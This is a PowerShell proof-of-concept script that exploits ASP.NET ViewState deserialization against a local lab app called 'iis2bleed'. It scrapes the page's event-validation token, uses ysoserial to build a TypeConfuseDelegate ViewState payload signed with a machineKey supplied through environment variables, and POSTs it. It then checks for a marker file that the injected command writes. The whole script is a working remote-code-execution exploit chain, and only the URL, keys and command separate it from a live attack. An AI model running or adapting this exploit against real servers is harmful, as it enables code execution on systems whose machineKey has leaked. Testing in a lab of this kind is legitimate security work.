# ViewState RCE validation against the iis2bleed lab app.
# Signs a TypeConfuseDelegate LosFormatter payload with the lab machineKey.
# The machineKey is not committed: set LAB_VALIDATION_KEY / LAB_DECRYPTION_KEY.
param(
    [string]$ValidationKey = $env:LAB_VALIDATION_KEY,
    [string]$DecryptionKey = $env:LAB_DECRYPTION_KEY
)
$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$page = 'https://127.0.0.1/iis2bleed/app.aspx'
$vk = $ValidationKey
$dk = $DecryptionKey
$gen = '8DC67581'
$marker = 'C:\Windows\Temp\viewstate-rce.txt'
$cmd = "cmd /c echo RCE-OK as %USERNAME% > $marker"
$ys = 'C:\lab\ysoserial\Release\ysoserial.exe'

$resp = Invoke-WebRequest -Uri $page -UseBasicParsing
$ev = [regex]::Match($resp.Content, 'name="__EVENTVALIDATION" id="__EVENTVALIDATION" value="([^"]+)"').Groups[1].Value
"eventvalidation length: $($ev.Length)"

$vs = & $ys -p ViewState -g TypeConfuseDelegate -c $cmd --generator=$gen `
    --validationalg=HMACSHA256 --validationkey=$vk `
    --decryptionkey=$dk --decryptionalg=AES --showraw | Out-String
$vs = $vs.Trim()
"viewstate length: $($vs.Length)"
if ($vs.Length -eq 0) { "ysoserial failed"; exit 1 }

Remove-Item $marker -ErrorAction SilentlyContinue
$body = @{
    '__VIEWSTATE'          = $vs
    '__VIEWSTATEGENERATOR' = $gen
    '__EVENTVALIDATION'    = $ev
    'Note'                 = 'lab'
    'Go'                   = 'Submit'
}
try {
    $r = Invoke-WebRequest -Uri $page -Method Post -Body $body -UseBasicParsing
    "POST status: $($r.StatusCode) content-length: $($r.Content.Length)"
} catch {
    "POST error: $($_.Exception.Message)"
    if ($_.Exception.Response) {
        "POST status: $([int]$_.Exception.Response.StatusCode)"
    }
}
Start-Sleep -Milliseconds 800
"marker exists: $(Test-Path $marker)"
if (Test-Path $marker) { Get-Content $marker }
